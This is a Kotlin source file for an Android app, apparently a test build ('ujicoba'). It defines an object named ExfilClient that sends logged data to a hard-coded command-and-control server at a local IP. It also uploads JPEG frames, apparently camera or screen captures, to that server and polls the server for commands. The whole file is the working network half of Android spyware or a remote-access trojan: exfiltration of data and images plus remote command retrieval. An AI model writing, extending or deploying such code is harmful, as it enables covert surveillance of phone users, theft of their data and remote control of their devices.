package com.ujicoba

import android.util.Log
import okhttp3.Call
import okhttp3.Callback
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import okhttp3.Response
import org.json.JSONObject
import java.io.IOException
import java.util.concurrent.TimeUnit

object ExfilClient {
    private const val TAG = "UjiCobaNet"
    private val client = OkHttpClient.Builder()
        .connectTimeout(10, TimeUnit.SECONDS)
        .writeTimeout(10, TimeUnit.SECONDS)
        .readTimeout(10, TimeUnit.SECONDS)
        .build()
    private const val C2_BASE = "http://192.168.1.3:8080"

    fun send(data: String) {
        val body = data.toRequestBody("text/plain".toMediaType())
        val req = Request.Builder().url("$C2_BASE/log").post(body).build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {
                Log.e(TAG, "send /log failed: ${e.message}")
            }
            override fun onResponse(call: Call, response: Response) {
                Log.d(TAG, "send /log OK: ${response.code}")
                response.close()
            }
        })
    }

    fun sendFrame(jpeg: ByteArray) {
        val body = jpeg.toRequestBody("image/jpeg".toMediaType())
        val req = Request.Builder().url("$C2_BASE/frame").post(body).build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {
                Log.e(TAG, "sendFrame failed: ${e.message}")
            }
            override fun onResponse(call: Call, response: Response) {
                Log.d(TAG, "sendFrame OK: ${response.code}")
                response.close()
            }
        })
    }

    fun pollCommand(callback: (String?) -> Unit) {
        val req = Request.Builder().url("$C2_BASE/cmd").get().build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {
                Log.e(TAG, "poll /cmd failed: ${e.message}")
                callback(null)
            }
            override fun onResponse(call: Call, response: Response) {
                response.use {
                    val body = it.body?.string() ?: "{}"
                    val cmd = try {
                        JSONObject(body).optString("cmd").ifBlank { null }
                    } catch (e: Exception) { null }
                    if (cmd != null) Log.d(TAG, "poll /cmd received: $cmd")
                    callback(cmd)
                }
            }
        })
    }
}
